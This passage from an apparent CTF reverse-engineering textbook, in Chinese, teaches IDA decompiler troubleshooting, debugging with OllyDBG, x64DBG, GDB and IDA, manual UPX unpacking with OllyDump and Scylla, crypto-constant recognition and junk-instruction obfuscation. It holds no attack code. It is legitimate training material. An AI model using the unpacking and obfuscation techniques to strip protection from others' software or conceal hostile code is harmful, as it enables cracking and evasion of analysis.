本节的挑战文件是 `3-UPX_packed_dump_SCY.exe`。

![](img/506531_1_En_5_Fig31_HTML.png)

图 5.31 应用相应的函数签名库

HexRays 在各种情况下经常失败，尤其是在无符号、高度优化的程序中。大多数失败是由于与函数相关的某些参数设置不正确造成的，例如函数的调用约定错误，导致参数解析失败或调用前后栈不平衡。

例如，如果一个 `__stdcall` 函数被错误地使用了 `__cdecl` 调用约定，这两种调用约定清理参数空间的方式不同，在跟踪栈指针时会导致问题；如果一个 `__thiscall` 函数被错误地识别为 `__fastcall`，该函数将多出一个不存在的参数；由于各种原因，如果一个 `__fastcall` 函数被错误地识别为只有一个参数的 `__cdecl` 函数，反编译器将无法在栈上找到参数，因为它实际上是使用寄存器来传递参数的。

以下是对两种场景的简要描述。

###### (1) 调用分析失败（参见 `3-UPX_packed_dump_SCY.exe`）

首先，使用前述的查找 `main()` 函数的技术，你可以快速在 `start()` 函数中找到对 `main()` 函数的调用（图 5.32），定位主函数并进入（图 5.33）。

![](img/506531_1_En_5_Fig32_HTML.png)

图 5.32 `start()` 函数

![](img/506531_1_En_5_Fig33_HTML.png)

图 5.33 `main()` 函数

如果我们把 `sub_271010` 的类型从 `int __thiscall sub_271010(_dword)` 改为 `int __cdecl sub_271010(_dword)`，那么 `sub_271010` 的类型将变为 `int __cdecl sub_271010(_dword)`。反编译器将自动重新编译以刷新，并弹出消息“调用分析失败”，参见图 5.34。

![](img/506531_1_En_5_Fig34_HTML.png)

图 5.34 调用分析失败

实际上，错误的原因是反编译器在查找此函数调用的参数时出错了。根据对话框前面的地址很容易找到错误的位置，然后修复函数的原型声明。在这种情况下，错误地址是 `0x271006`，按 `G` 跳转到目标地址，你可以看到 `call sub_271010`，这就是你刚刚修改的函数。将 `sub_271010` 的函数原型改回原来的样子，然后你就可以再次反编译了。

###### (2) sp 分析失败

在较高优化级别下，编译器会使用 `rsp` 来引用所有局部变量，而不是使用帧指针 `rbp`。为了找到局部变量，IDA 通过跟踪每条修改 `rsp` 的指令来查找和解析它们。如果 IDA 在跟踪 `rsp` 时出现问题，将导致反编译失败。

通常，这个问题的根本原因是函数调用的调用约定不正确或该函数的参数数量不正确，这导致 IDA 错误计算栈指针的变化量。

对于这种情况，选择“选项 → 常规”菜单，并在弹出的对话框中勾选“栈指针”，参见图 5.35。

![](img/506531_1_En_5_Fig35_HTML.png)

图 5.35 弹出的对话框

然后，反汇编窗口中每行地址旁边会多出一列。IDA 分析每条指令的栈偏移量，参见图 5.36。对于不使用动态长度数组的程序，在初始化完成后，调用前后的栈偏移量保持不变。

![](img/506531_1_En_5_Fig36_HTML.png)

图 5.36 IDA 分析每条指令的栈偏移量

当你遇到这样的问题时，你需要逐一查看栈指针，并将它们与正常的栈指针变化模式进行比较。然后你就可以快速识别出有问题的区域并相应地进行修改。

##### 4. 探索 IDA 的其他功能

你可以了解更多关于 IDA 能做什么以及如何使用它，例如浏览 IDA 的菜单，查看不同位置的右键快捷方式，在“选项 → 快捷方式”中查看所有快捷方式的列表，等等。

## 5.3 动态调试与分析

逆向分析的另一个基本方法是动态分析。动态分析实际上是运行程序并观察程序运行时的各种行为，从而分析程序的功能和算法。这需要一个调试器，它可以在程序运行时观察程序的寄存器、内存和其他上下文信息，也可以在指定地址停止程序，等等。本节将介绍动态调试的基本方法和常用调试器的使用。

### 5.3.1 调试原理

如果你使用过 IDE 调试器，你会知道调试的各种操作：在某个点设置断点以中断程序；然后逐行跟踪程序，根据需要选择进入或跳过一个函数。在跟踪时查看变量的值以了解程序的状态，这使得更容易找到程序中的问题。

没有源代码的调试过程与之类似。只是从源代码级别的跟踪变成了汇编语句级别的跟踪。你将查看寄存器、栈、内存，而不是具有已知符号信息的变量。

### 5.3.2 OllyDBG 和 x64DBG

OllyDBG 和 x64DBG 都是用于调试 Windows 可执行文件的调试器。x64DBG 是一个新秀，支持调试 32 位和 64 位程序。它不断发展并添加新功能，而 OllyDBG (OD) 仅支持 32 位程序且不再更新。

OD 似乎不再必要了。但由于其发布较早，并且有大量社区贡献的脚本和插件实现了脱壳、反调试等高级功能，它仍然有一席之地。

x64DBG 具有与 OD 类似的界面、功能和快捷方式，使其更容易学习。x64DBG 有一个官方网站，可以直接下载。OD 的非官方修改版本更受欢迎。

##### (1) 打开文件

打开调试器后，你可以看到两个调试器的界面几乎相同。用户可以将文件拖入主界面，也可以使用菜单栏打开。打开文件后，每个窗口的内容将出现。x64DBG 的布局与 OD 相同。左上区域是反汇编结果，左下区域是内存数据，右下区域是栈数据，右上区域是寄存器。

##### (2) 控制程序运行



在反汇编窗口中，按 `F2` 可切换当前地址的断点状态。按 `F8` 单步跳过，`F7` 单步步入，`F4` 运行到光标位置，`F9` 运行。常见的断点位置包括程序内的地址和程序调用的 API。此外，它还能在程序操作（读取/写入/执行）特定内存单元时中断程序。这利用了 CPU 内置的硬件断点机制和 Windows 提供的异常处理机制。硬件断点速度更快，但数量有限。在内存/栈窗口中选择目标地址，然后右键单击它，从弹出的快捷菜单中选择“断点 → 硬件断点”或“读取/写入 → 选择长度”。`OllyDBG` 中的操作与 `x64DBG` 类似，但它无法在栈窗口中设置断点。

###### 简单脱壳

本节的挑战是 `3-UPX`。Windows 下调试的一个特殊场景是脱壳。“壳”是一种特殊类型的程序，它转换程序以重新生成可执行文件。它在运行时恢复存储在可执行文件中的全部或部分转换结果，然后恢复原始程序的执行。壳的存在有两个原因：压缩壳用于减小程序大小，加密壳使破解者更难逆向程序。加密壳通常会增加二进制大小，因此需要与压缩壳结合使用。

有些壳专注于压缩代码以生成更小的可执行文件，例如 `UPX`、`ASPack` 等。有些壳专注于保护代码以防止攻击者，例如 `VMP`、`ASProtect` 等。

“脱壳”意味着将加壳的二进制文件恢复为原始程序。由于加密壳的复杂性需要大量经验来处理，我们将不深入探讨。

本节我们将重点介绍 `UPX`，这是最广泛使用的壳。它是一个历史悠久的开源压缩壳，支持多种平台和架构。

脱壳 `UPX` 的两种方法如下。

*   静态方法：`UPX` 提供了一个脱壳器，可以使用命令行参数 `-d`。有时它会失败，你需要切换到正确的 `UPX` 版本。

*   动态方法：`UPX` 是开源软件，保护者可以修改一些标识符，使官方标准版本的 `UPX` 无法脱壳。`UPX` 中有很多东西可以更改，如果它被修改过，人们通常使用动态脱壳。

由于静态脱壳相对简单，无需进一步说明。我们将继续使用动态脱壳方法。

可执行文件被操作系统加载后，寄存器和栈将存储一些操作系统预填充的值。壳程序应保留这些数据（状态），以确保程序能够正确执行。

通常，栈中的数据不应被更改，简单的壳会选择将此类信息推入栈中（在栈上分配新空间）。x86 汇编指令 `pushad` 可以轻松地将所有寄存器一次性推入栈中。加载后，可以看到程序以 `pushad` 指令开始，参见图 5.37。如果我们在 `pushad` 执行后在栈底设置一个硬件读断点，程序在使用 `popad` 指令执行恢复操作时将被中断。

![图 5.37 OllyDBG 窗口](img/506531_1_En_5_Fig37_HTML.png)

因此，单步跳过 `pushad` 指令（按 `F8`），然后设置硬件读断点。在 `OllyDBG` 中，只需右键单击寄存器区域，然后在弹出的快捷菜单中选择“HW break [ESP]”。`x64DBG` 可以通过在栈窗口中使用右键快捷菜单来设置。

设置完成后，按 `F9` 运行程序。它将在不同的地址再次被中断，参见图 5.38。

![图 5.38 OllyDBG 调试程序](img/506531_1_En_5_Fig38_HTML.png)

实际上，这是一个清除栈空间的循环，不是实际的程序代码。但代码后面跟着一个远跳转（从 `0x43208C` 到 `0x404DDC`），跳转到原始代码（壳程序通常与原始程序代码在不同的段中）。

硬件断点现在已完成其任务，我们需要删除它。在 `OD` 的菜单中选择“调试 → 硬件断点”以列出所有硬件断点，参见图 5.39，并删除它们。

![图 5.39 硬件槽](img/506531_1_En_5_Fig39_HTML.png)

将光标移动到最后一个 `jmp`，按 `F4` 使程序执行到光标处。然后按 `F8` 执行跳转。参见图 5.40 和 5.41，我们可以在此时观察到原始代码。

![图 5.40 OllyDBG 调试窗口](img/506531_1_En_5_Fig40_HTML.png)

![图 5.41 OllyDBG 调试窗口](img/506531_1_En_5_Fig41_HTML.png)

在 `OD` 中选择“插件 → OllyDump → 转储正在调试的进程”菜单命令，并在弹出的对话框中指定参数，参见图 5.42。

![图 5.42 OllyDBG 弹出对话框](img/506531_1_En_5_Fig42_HTML.png)

单击“Get EIP as OEP”按钮，然后单击“Dump”按钮并保存以完成脱壳。

运行程序，发现它可以正确运行（参见图 5.43）。然后我们可以使用 `IDA` 并发现它已完全恢复（参见图 5.44）。

![图 5.43 运行 3-UPX_unpacked.exe](img/506531_1_En_5_Fig43_HTML.png)

![图 5.44 恢复的程序](img/506531_1_En_5_Fig44_HTML.png)

注意：除了最后一步使用 `IDA` 外，其余操作应在 Windows XP 下进行。原因如下：

*   Windows XP 之后，Windows 引入了 `ASLR`（地址空间随机化）。程序每次运行时都需要重定位（将地址引用修复到正确位置）。恢复重定位信息更加困难。

*   Windows Vista 之后，NT 内核开始引入 MinWin。出现了大量的 `api-ms-XXXX` DLL，这导致依赖 NT 内核特性的工具出现问题，例如 `OllyDump` 的导入表搜索。

*   Windows 10 之后，一些 API 已被更改，导致 `OllyDump` 的基地址无法正确填充。

`x64DBG` 解决了除重定位之外的所有这些问题，相应的脱壳工具可以通过“插件 → Scylla”菜单打开，参见图 5.45。

![图 5.45 Scylla 工具](img/506531_1_En_5_Fig45_HTML.png)

单击“IAT Autosearch”按钮，然后单击“Get Imports”按钮。按 `Delete` 按钮删除“Imports”中标记为红色“x”的条目。然后单击“Dump”按钮将内存转换为可执行文件。之后，单击“Fix Dump”按钮修复导入表。最后，我们完成了脱壳。



生成的程序可以在 IDA 中分析，但由于重定位信息未修正，无法直接运行。实际上没有必要修正重定位信息。你可以使用 CFF Explorer 等工具修改 Nt Header 的“Characteristics”，选择“Relocation info stripped from file”，参见图 5.46。这样可以防止程序因 ASLR 而重定位，从而使程序正常运行，参见图 5.47。

![](img/506531_1_En_5_Fig46_HTML.png)

图 5.46

CFF Explorer 工具

![](img/506531_1_En_5_Fig47_HTML.png)

图 5.47

运行 3-UPX_packed_dump_SCV.exe

### 5.3.3 GDB 调试

在 Linux 中，人们通常使用 GDB 进行调试。本节简要介绍 GDB 的配置和使用方法。

#### 1. GDB 环境配置

原始的 GDB 使用起来比较困难。如果你想查看反汇编、内存、栈、寄存器等信息，必须手动输入命令。因此，出现了各种 GDB 插件，如 Gef、peda、Pwndbg 等。本节介绍 Pwndbg，它提供了一种简单直观的 GDB 使用方式。此外，它可以与 IDA 集成。要安装 Pwndbg，请访问其 GitHub 主页 `https://github.com/pwndbg/pwndbg`。你可以在“How”部分找到安装步骤。安装后，每次启动 GDB 时，Pwndbg 插件都会自动加载。

#### 2. 打开文件

你可以通过以下三种方式让 GDB 打开目标文件。

1.  以 `gdb ./2-simpleCrackme` 的形式指定可执行文件（适用于不需要参数的程序）。
2.  使用 GDB 的 `--args` 参数，例如 `gdb --args ./ping -c 10 127.0.0.1`。
3.  打开 GDB 后，使用 `file` 命令指定目标文件。

#### 3. 调试

与图形化工具不同，GDB 的调试完全通过命令控制，而非快捷键。

##### (1) 执行

*   `r` (run)：启动程序。
*   `c` (continue)：让暂停的程序继续执行。
*   `si` (step instruction)：执行一条机器指令，然后停止并返回调试器。
*   `ni` (next instruction)：执行一条机器指令，但如果遇到函数调用，则继续执行直到函数返回。
*   `finish`：继续运行，直到当前选定栈帧中的函数返回之后。

##### (2) 查看内存和表达式等

*   `x/dddFFF`：`ddd` 代表长度，`FFF` 代表格式，例如 `x/10gx`，你可以在 http://visualgdb.com/gdbreference/commands/x 查看格式列表。
*   `p` (print)：打印表达式的值，例如 `p 1+1`，`p` 命令后面也可以跟指定的格式，例如 `p/x 111222`。

##### (3) 断点相关命令

*   `b` (break)：`b *location`，location 可以是十六进制数、名称等，例如 `b *0x8005a0` `b *main`。`*` 表示断点将设置在指定地址，而不是对应的源代码行。
*   `info b` 或 `info bl` (Pwndbg)：列出所有断点（每个断点都有自己的 id）。
*   `del` (delete)：删除指定 id 的断点，例如 `del 1`。
*   `clear`：移除指定位置的断点，例如 `clear *main`。

##### (4) 修改数据

*   修改寄存器：`set $rax = 0x100000`。
*   修改内存：`set {type of value to assign} address = value`，例如 `set {int}0x405000 = 0x12345`。

请注意，GDB 不会在入口点暂停程序，因此用户需要在程序执行前设置断点。此外，GDB 不会像 OD 或 x64DBG 那样自动保存用户的断点数据。它需要用户每次重新设置断点。在 GDB 的命令行中，直接按回车键表示重复上一个命令。

#### 4. IDA 集成

Pwndbg 提供了 IDA 集成脚本，只需在 IDA 中运行 `ida_script.py`（可在 Pwndbg 中找到），IDA 将监听 `http://127.0.0.1:31337`。你可以让 Pwndbg 连接到 IDA 并使用 IDA 的各种功能。考虑到很多人在 Windows 上使用 IDA，在 Linux 虚拟机上使用 Pwndbg。最好修改脚本，将监听地址从 `127.0.0.1` 改为 `0.0.0.0`。然后在 GDB 中运行 `config ida-rpc-host "主机 IP"` 并重启 GDB 即可生效，参见图 5.48。

![](img/506531_1_En_5_Fig48_HTML.png)

图 5.48

GDB 窗口

要使程序在 `main()` 函数开始处暂停，执行 `b *main` 命令，然后你可以用 `r` 命令运行程序。

当程序被中断时，Pwndbg 会自动显示当前的反汇编、寄存器值、栈内容等程序状态。当启用 IDA 集成时，它会显示对应的反汇编伪代码，并在 IDA 中高亮并定位对应的地址，参见图 5.49。

![](img/506531_1_En_5_Fig49_HTML.png)

图 5.49

IDA 高亮代码

此外，你可以在 GDB 中使用 `$ida("xxx")` 命令通过 IDA 中的符号获取地址。该地址会自动重定位到正确的偏移量。例如，图 5.50 中显示的 `main` 地址在 IDA 中是 `0x7aa`，但获取到的地址被重定位到了 `0x55555547aa`。

![](img/506531_1_En_5_Fig50_HTML.png)

图 5.50

`$ida("main")` 命令

### 5.3.4 IDA 调试器

上述工具仅限于单一平台，并且各自有一套用户交互方法。这无疑增加了学习成本。此外，它们的代码分析能力远弱于 IDA。是否存在一个工具，既能利用 IDA 和 HexRays 强大的分析能力，又能调试 Windows、Linux，甚至嵌入式和 Android 平台？

答案是肯定的。IDA 从早期开始就内置了调试器，它巧妙地利用了模块化设计，将前端和后端分离，从而可以使用现有的调试工具，如 WinDbg、GDB、QEMU、Bochs 等。IDA 本身也为不同平台提供了专用的远程调试后端。

随着发展，HexRays 也增加了调试功能，允许你调试反编译的伪代码并查看变量，就像在源代码级别调试一样。

以下介绍一些 IDA 的调试后端及其用法。

#### 1. 选择 IDA 调试后端

顶部有一个下拉菜单，你可以选择使用哪个后端。许多用户使用 Windows 版本的 IDA，可以直接调试 Windows 32 位和 64 位程序。Linux 程序需要远程调试器，如图 5.51 和 5.52 所示。

![](img/506531_1_En_5_Fig51_HTML.png)

图 5.51

Windows IDA 选择调试器

![](img/506531_1_En_5_Fig52_HTML.png)

图 5.52

Linux IDA 选择调试器

以下介绍本地和远程调试的使用步骤。

#### 2. 本地调试

本节讨论 Windows 版本的 IDA，使用程序 4-debugme。加载到 IDA 后，我们可以看到程序正在使用一种 base64 变体解码一个内部字符串。考虑到所需的明文将在运行时生成，使用调试直接从内存中抓取最终解码结果更为方便。

*   <1> 选择后端。选择调试器后端 `Local Windows debugger` 以使用 IDA 的内置调试器。



## 2. 开始调试

IDA 的调试功能与 OD 和 x64DBG 基本相同。要启动程序，只需按`F9`键。也可以通过点击工具栏中相应的绿色三角形图标来启动程序。在开始调试之前，IDA 会弹出一个确认对话框。点击“Yes”按钮继续。

## 3. 调试文件路径与设置

被调试文件的默认路径是输入文件的路径。如果目标文件不存在或因任何其他原因加载失败，IDA 将弹出警告对话框，并在确认后显示“Debug application setup”窗口，参见图 5.53。通过“Debugger → Process options”菜单也可以打开此设置窗口。

设置完成后，点击“OK”，IDA 将尝试再次开始调试程序。如果不想继续调试，点击“Cancel”。

![图 5.53](img/506531_1_En_5_Fig53_HTML.png)

**图 5.53 调试应用设置**

IDA 不会在程序入口点自动设置断点。用户需要提前手动设置断点。

请注意，IDA 7.0 的 32 位本地调试似乎有一个已知的 bug，会触发`Internal Error 1491`。如果需要调试 32 位 Windows 程序，可以使用 IDA 6.8 或其他版本。

## 4. 设置断点

IDA 的断点可以通过快捷键`F2`设置，也可以通过点击图形界面左侧的小蓝点来设置。设置断点后，相应行的背景色将变为红色以突出显示。

同时，IDA 支持使用反编译伪代码进行调试，也支持在反编译伪代码行上设置断点。伪代码窗口中行号左侧有蓝点。这些蓝点与反汇编窗口左侧的蓝点功能相同，用于切换断点状态。通过点击这些蓝点，伪代码的相应行将变为红色背景，类似于反汇编窗口中的断点。

对于`4-debugme`，在`main`函数上设置断点，参见图 5.54，然后运行程序调试伪代码。运行后，程序将自动中断并打开伪代码窗口。如果伪代码窗口未打开，请点击菜单栏上的按钮切换到伪代码窗口。在伪代码窗口中，将要执行的代码行将被高亮显示，参见图 5.55。

![图 5.54](img/506531_1_En_5_Fig54_HTML.png)

**图 5.54 IDA 断点**

![图 5.55](img/506531_1_En_5_Fig55_HTML.png)

**图 5.55 IDA 在断点处停止调试**

## 5. 查看变量

当程序暂停时（例如触发断点），选择“Debugger → Debugger windows → Locals”菜单，打开查看局部变量的窗口，参见图 5.56。

![图 5.56](img/506531_1_En_5_Fig56_HTML.png)

**图 5.56 打开局部变量窗口**

默认情况下，Locals 窗口与伪代码窗口一起显示，参见图 5.57，并且可以拖动到一侧，与伪代码并排查看，参见图 5.58。

![图 5.57](img/506531_1_En_5_Fig57_HTML.png)

**图 5.57 Locals 窗口**

![图 5.58](img/506531_1_En_5_Fig58_HTML.png)

**图 5.58 Locals 窗口和反编译器窗口**

单步执行程序以通过`scanf`，您将看到程序进入运行状态，等待用户输入。在程序中输入内容后，程序将再次暂停。现在 Locals 窗口中的`Dst`变量显示您刚刚输入的值（本例中为`aab`），参见图 5.59。红色表示这些变量的值已更改（与 Visual Studio 中的行为相同）。

![图 5.59](img/506531_1_En_5_Fig59_HTML.png)

**图 5.59 红色表示变量值已更改**

继续执行到`base64_decode`，我们可以看到`v5`已更改为另一个值，参见图 5.60。然而，`v5`实际上是一个保存正确输入的字符串。那么，我们如何获取`v5`指向的字符串内容呢？

![图 5.60](img/506531_1_En_5_Fig60_HTML.png)

**图 5.60 更改后的 v5 值**

有两种查看`v5`内容的方法。

1.  在 Locals 窗口的 Location 列中，我们可以看到`v5`存储在`RDI`中。点击值（`RDI`的值）右侧的按钮，跳转到反汇编窗口中的相应位置，参见图 5.61。

    您可以看到 flag 就在眼前，参见图 5.62。继续使用前面描述的数据类型转换操作：按`'a'`将其转换为字符串，参见图 5.63。

2.  将`v5`的类型从`_BYTE *`修改为`char *`。HexRays 会认为`v5`是一个字符串并在 Locals 中显示它。在伪代码窗口中，按`Y`将`v5`更改为`char*`并确认，然后在 Locals 窗口中右键单击并选择 Refresh，结果如图 5.64 所示。

到目前为止，我们已经成功使用调试在内存中找到了 flag。请注意，IDA 中变量的行为与 C 中的变量并不完全相同。IDA 中的变量具有特殊的生命周期，特别是那些存储在寄存器中的变量。在一定范围之后，它们的值将被其他值覆盖，这是不可避免的。因此，当变量远离引用位置时，Locals 中的变量值是不可靠的。只有在变量被引用或变量的生命周期明确已知时，才信任 Locals 中显示的值。

![图 5.61](img/506531_1_En_5_Fig61_HTML.png)

**图 5.61 RDI 值**

![图 5.62](img/506531_1_En_5_Fig62_HTML.png)

**图 5.62 flag 字符**

![图 5.63](img/506531_1_En_5_Fig63_HTML.png)

**图 5.63 flag 字符串**

![图 5.64](img/506531_1_En_5_Fig64_HTML.png)

**图 5.64 Locals 窗口中的 flag**

## 6. 远程调试配置

本节使用适用于 Windows 的 IDA 7.0 和文件`2-simpleCrackme`。本节详细解释如何使用远程调试工具。远程调试类似于本地调试，只是要调试的可执行文件在远程计算机上运行。IDA 的远程调试服务器位于 IDA 安装目录的`dbgsrv`目录中，参见图 5.65。

![图 5.65](img/506531_1_En_5_Fig65_HTML.png)

**图 5.65 dbgsrv 文件夹**

IDA 为所有主要桌面系统（从 Windows、Linux、Mac 到移动 Android）提供调试服务器。用户可以根据所需的架构选择相应的服务器。

`2-simpleCrackme`文件是在 Linux 上运行的 x86-64 架构程序，因此您应该选择`linux_server64`调试服务器。如果您在没有参数的 Linux 虚拟机中运行调试服务器，调试服务器将在`0.0.0.0:23946`上监听。

在 IDA 中选择`Remote Linux debugger`作为调试后端，然后设置`Process options`。所有路径必须在远程主机上，例如被调试可执行文件所在的`/tmp`目录。虚拟机的地址是`linux-workspace`（参见图 5.66）。设置参数并点击“OK”按钮保存。

![图 5.66](img/506531_1_En_5_Fig66_HTML.png)

**图 5.66 调试应用设置**



其余部分基本上与本地调试相同，IDA 将通过弹出对话框加载文件（见图 5.67），等待用户确认访问远程文件。点击“是”按钮。
![](img/506531_1_En_5_Fig67_HTML.png)

图 5.67

弹出对话框

IDA 已成功设置断点并准备调试，见图 5.68。远程服务器也会显示日志，见图 5.69，从中可以判断 IDA 是否已成功连接到远程主机。
![](img/506531_1_En_5_Fig68_HTML.png)

图 5.68

IDA 设置断点

![](img/506531_1_En_5_Fig69_HTML.png)

图 5.69

Linux 运行远程调试服务器

请注意，通过远程调试运行的程序与调试服务器共享同一个控制台。用户可以通过直接在服务器控制台中输入来与被调试的程序进行交互。

Windows 的远程调试服务器使用方法类似，因此我们在此不再赘述其用法。

## 5.4 常见算法识别

在 CTF 的逆向工程挑战中，某些成熟的算法出现得非常频繁。如果我们能识别这些算法，就能更高效地进行分析。本节介绍一些常见的算法识别技术。

### 5.4.1 通过特殊常量识别

许多常见算法，如 `AES`、`DES` 等，在计算中会使用常量，这些常量通常为了提高效率而被硬编码到程序中。通过识别这些常量，可以对可能使用的算法做出快速粗略的判断。表 5.5 展示了常见算法常用的常量。

表 5.5

常见算法常用的常量

| 算法 | 常量（十六进制，除非另有说明） | 备注 |
| --- | --- | --- |
| TEA 系列 | `9e3779b9` | Delta 值 |
| AES | `63 7c 77 7b f2 6b 6f c5 ...` | S-Box |
| `52 09 6a d5 30 36 a5 38 ...` | S-Box 逆 |
| DES | `3a 32 2a 22 1a 12 0a 02 ...` | 置换表 |
| `39 31 29 21 19 11 09 01 ...` | PC-1 |
| `0e 11 0b 18 01 05 03 1c ...` | PC-2 |
| `0e 04 0d 01 02 0f 0b 08 ...` | S-Box |
| BlowFish | `243f6a88 85a308d3 13198a2e 03707344` | P-array |
| MD5 | `67452301 efcdab89 98badcfe 10325476` | 初始寄存器值 |
| `d76aa478 e8c7b756 242070db c1bdceee ...` | Ti 数组常量 |
| SHA1 | `67452301 efcdab89 98badcfe 10325476 c3d2e1f0` | 初始寄存器值 |
| CRC32 | `00000000 77073096 ee0e612c 990951ba` | CRC 表 |
| Base64 | 字符串 "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/" | 字符集 |

通过这种简单的识别方法，许多人已经为各种分析工具开发了常量查找插件，例如 IDA 的 `FindCrypt`、PEiD 的 `KANAL` 等，这些在分析可执行文件时非常方便。图 5.70 展示了使用 `FindCrypt` 插件分析一个使用了 `AES`（Rijndael）和 `MD5` 算法的程序的结果。
![](img/506531_1_En_5_Fig70_HTML.png)

图 5.70

使用 `FindCrypt` 插件分析的结果

显然，对抗这种分析方法非常简单，即故意修改这些常量。因此，常量识别只能作为一种快速判断的手段。做出判断后，需要进行复现（即使用另一种语言如 C 重新实现该算法并测试其输出）或动态调试来验证判断是否正确。

### 5.4.2 通过特征操作识别

当常量不足以识别算法时，我们可以深入二进制文件内部，通过分析程序是否使用了某些特征操作来推断其是否使用了特定算法。表 5.6 给出了 CTF 逆向工程挑战中一些常用算法的操作。

表 5.6

常见算法的操作

| 算法 | 特征操作（伪代码） | 描述 |
| --- | --- | --- |
| RC4 | `i = (i + 1) % 256;`<br>`j = (j + s[i]) % 256;`<br>`swap(s[i], s[j]);`<br>`t = (s[i] + s[j]) % 256;` | 密钥流生成 |
| `j = (j + s[i] + k[i]) % 256;`<br>`swap(s[i], s[j]);`<br>256 个循环 | S-box 变换 |
| Base64 | `b1 = c1 >> 2;`<br>`b2 = ((c1 & 0x3) << 4) | (c2 >> 4);`<br>`b3 = ((c2 & 0xF) << 2) | (c3 >> 6);`<br>`b4 = c3 & 0x3F;` | 8 位到 6 位 |
| TEA 系列 | `((x << 4) + kx) ^ (y + sum) ^ ((y >> 5) + ky)` | 轮函数 |
| MD5 | `( X & Y ) | ( (~X) & Z )`<br>`( X & Z ) | ( Y & (~Z) )`<br>`X ^ Y ^ Z`<br>`Y ^ ( X | (~Z) )` | F 函数<br>G 函数<br>H 函数<br>I 函数 |
| AES | `x[j] = s[i][(j+i) % 4]`<br>4 个循环<br>`s[i][j] = x[j]`<br>4 个循环<br>总共 4 个循环 | ShiftRows |
| DES | `L = R`<br>`R = F(R, K) ^ L` | Feistel 结构 |

特征操作识别也是一种快速判断方法。它需要在动态调试或算法复现后才能得出结论。

### 5.4.3 第三方库识别

为了提高编程效率，许多人选择使用现成的库，例如系统库或第三方库，来实现常用算法。对于动态链接库，函数名的符号信息可以很容易地识别。然而，对于静态链接的第三方库，识别这些信息则更为困难。本节描述如何在 IDA 中识别第三方库。

1.  **字符串识别**

许多第三方库会附带版权信息和库使用的其他字符串（如错误消息）。在静态编译时，这些字符串会被放入二进制文件中。通过查找这些字符串，可以快速确定使用了哪些第三方库，以便进一步分析。图 5.71 展示了使用字符串信息判断程序是否使用了 `MIRACL` 库的示例。
![](img/506531_1_En_5_Fig71_HTML.png)

图 5.71

`MIRACL` 库的关键字符串

2.  **函数签名识别**

有时在识别出程序使用的库后，还需要识别特定的函数。在本书前面的章节中，我们已经简要描述了如何使用 IDA 的签名匹配功能来识别 C 库函数。实际上，此功能不仅限于识别 C 库。每个二进制函数都可以有自己的签名。对于同样由二进制机器码组成的第三方库函数，IDA 也可以快速地将函数名、参数等信息与相应的签名库进行匹配。IDA 自带了许多常见库（除 C 运行时库外）的签名文件，例如 Visual C++ MFC 库。

读者可以按照上述方式加载函数签名，也可以通过 IDA 文件菜单中的“Load File → FLIRT Signature file”来选择，如图 5.72 和 5.73 所示。
![](img/506531_1_En_5_Fig72_HTML.png)

图 5.72

可用库模块列表

![](img/506531_1_En_5_Fig73_HTML.png)

图 5.73

可用库模块列表



如果 IDA 没有预置的库函数签名来识别，你可以在互联网上找到合适的签名库，例如 `https://github.com/push0ebp/sig-database` 或 `https://github.com/Maktm/FLIRTDB`。或者，你可以利用 IDA SDK 中提供的 FLAIR 工具，基于现有的静态库文件（如 `.a`、`.lib` 等）创建自己的签名，将其放入 `sig` 文件夹，然后在 IDA 中加载。关于 FLAIR 工具的使用，请参考互联网上的信息。

##### 二进制相似性

由于编译标志或环境等各种方式的差异，签名可能无法与提供的库完全匹配。然而，即使编译环境不同，使用相同库的二进制文件中编译后的库函数之间也存在相似性。如果我们知道程序员使用了某个库，并且如果我们能获得一个包含调试符号且也使用该库的静态编译二进制文件，我们就可以使用二进制相似性方法来识别每个库函数。

一个流行的二进制比较工具是 BinDiff (`https://www.zynamics.com/bindiff.html`)，它最初由 Zynamics 开发，后来被 Google 收购并作为免费软件发布。该工具既可作为独立工具使用，也可作为 IDA 的插件，功能非常强大。

当我们准备好要逆向的文件和我们自己编译的文件（带有调试符号）后，我们可以在 IDA 中加载 BinDiff，然后分别加载两个文件的 IDB，稍等片刻即可看到比较结果，参见图 5.74。

![图 5.74 BinDiff 的比较结果](img/506531_1_En_5_Fig74_HTML.png)

比较结果将显示两个函数之间的相似性、它们的更改以及各自的函数名称，可以双击跳转到特定函数。如果你能手动确定两个函数确实是相同的，你可以使用快捷菜单重命名该函数。一般来说，如果比较显示两个函数几乎没有变化（相似度极高，更改为无或仅有 I）且它们不是空函数，那么它们很可能是同一个函数。如果有少量更改（相似度在 0.9 左右，2-3 处更改），你需要手动查看以做出判断。

## 5.5 二进制代码保护与混淆

在现实生活中，攻防博弈无处不在。为了防止你的二进制程序被逆向工程，许多软件程序使用各种方法为程序设置障碍。二进制代码的保护极其多样和灵活，例如，对汇编指令进行一定程度的混淆可以干扰静态分析中的反汇编过程；各种反调试技术可以穿插在程序中，以有效防御动态分析。对程序中的关键算法进行虚拟化会给逆向工程师带来极大的阻力。在本节中，我们将结合 CTF 和实际生产环境中的常见保护方法，讨论二进制代码保护与混淆。

### 5.5.1 反静态分析

加载二进制程序后，逆向工程中常用的工具如 IDA Pro，或较新的工具如 Ghidra，首先会反汇编程序：将机器码转换为汇编指令，并根据反汇编结果进行进一步分析。显然，如果反汇编结果受到干扰，那么静态分析将变得非常困难。此外，反汇编结果的正确性将直接影响 Hex-Rays Decompiler 等反编译工具的正确性。因此，许多开发者选择对汇编指令做手脚，以防止反编译器生成逻辑清晰的伪代码，从而增加逆向工作者的工作量。

干扰反汇编器的最简单方法是在代码中添加垃圾指令。垃圾指令是程序中完全冗余、不影响程序功能但会干扰逆向工程过程的指令。垃圾指令没有固定的形式。以下是一些垃圾指令的示例（除非另有说明，本节中的汇编代码均为 x86 32 位汇编）。考虑以下汇编代码。

```assembly
push ebp
mov ebp, esp
sub esp, 0x100
```

这个片段是一个常见的函数头，反汇编器经常用它来确定函数的起始地址并计算堆栈指针。如果你添加一些相互抵消的操作，例如：

```assembly
push ebp
pushfd
add esp, 0xd
nop
sub esp, 0xd
popfd
mov ebp, esp
sub esp, 0x100
```

那么代码的复杂性会显著增加，但实际执行的操作效果不会改变。此外，`pushfd` 和 `popfd` 等指令在某些逆向工具解析堆栈指针时会导致错误。

